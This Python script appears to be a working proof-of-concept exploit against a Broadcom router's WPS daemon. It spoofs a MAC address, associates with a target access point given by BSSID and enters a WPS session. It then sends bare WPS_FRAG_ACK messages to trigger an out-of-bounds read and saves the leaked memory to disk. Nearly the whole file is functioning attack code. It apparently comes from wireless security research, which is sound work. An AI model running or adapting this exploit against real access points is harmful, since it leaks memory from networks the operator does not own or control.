#!/usr/bin/env python3
"""If the WPS daemon is stuck in FRAGMENTING with the calibrated pointer, a bare
WPS_FRAG_ACK should make sendNextFrag read from it. Associate, enter WPS, FACK."""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import sink  # noqa: E402
from wifit3_wpsplinter import _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} op={ev.eap.wsc_opcode} attrs={len(ev.eap.raw_wsc_attrs)}"
    return "event"


def hexdump(data: bytes) -> None:
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        hexpart = " ".join(f"{b:02x}" for b in chunk)
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print(f"  {i:04x}  {hexpart:<47}  {text}")


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    print(f"[*] adapter {iface.name} ({iface.description})")
    try:
        if not await iface.connect():
            print("[-] connect failed")
            return 1
    except Exception as exc:
        print(f"[-] connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(None, bssid)
    if fake is None:
        print("[-] cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()
    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    async def open_session():
        identity_id, wsc_id, early = await enter_wps(transport, send)
        print(f"[*] identity={identity_id} wsc={wsc_id} early={describe(early)}")
        if early is not None:
            return None
        if wsc_id is None and identity_id is None:
            print("[-] no EAP id")
            return None
        return wsc_id if wsc_id is not None else identity_id

    def save_leak(ev) -> bool:
        if ev is None or ev.eap is None or not ev.eap.raw_wsc_attrs:
            return False
        leaked = bytes(ev.eap.raw_wsc_attrs)
        print(f"[=] leaked {len(leaked)} bytes")
        hexdump(leaked[:1024])
        out = sink(f"leak-{int(time.time())}.bin")
        out.write_bytes(leaked)
        print(f"[=] saved {out}")
        return True

    async def try_fack(fack_id: int):
        print(f"[*] sending WPS_FRAG_ACK id {fack_id}")
        await send(_wsc(fack_id, b"", opcode=M.WSC_FRAG_ACK))
        ev = await next_event(transport, args.wait)
        print(f"[=] reply: {describe(ev)}")
        return ev

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        base_id = await open_session()
        if base_id is None:
            return 1
        # The daemon's current id is the likely match, so try it first; the
        # second candidate is the retransmission-filter escape. A deauth or
        # Failure ends the STA, so re-enter WPS before the fallback.
        ev = await try_fack(base_id)
        if save_leak(ev):
            return 0
        second = (base_id + 1) & 0xFF
        ended = ev is not None and (
            getattr(ev, "leave_frame", 0)
            or (ev.eap is not None and ev.eap.is_eap_failure))
        if ended:
            base_id = await open_session()
            if base_id is None:
                return 1
            second = (base_id + 1) & 0xFF
        ev = await try_fack(second)
        if save_leak(ev):
            return 0
        return 1
    except Exception as exc:
        logging.exception("fack leak failed")
        print(f"[-] {exc}")
        return 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--wait", type=float, default=5.0)
    args = parser.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
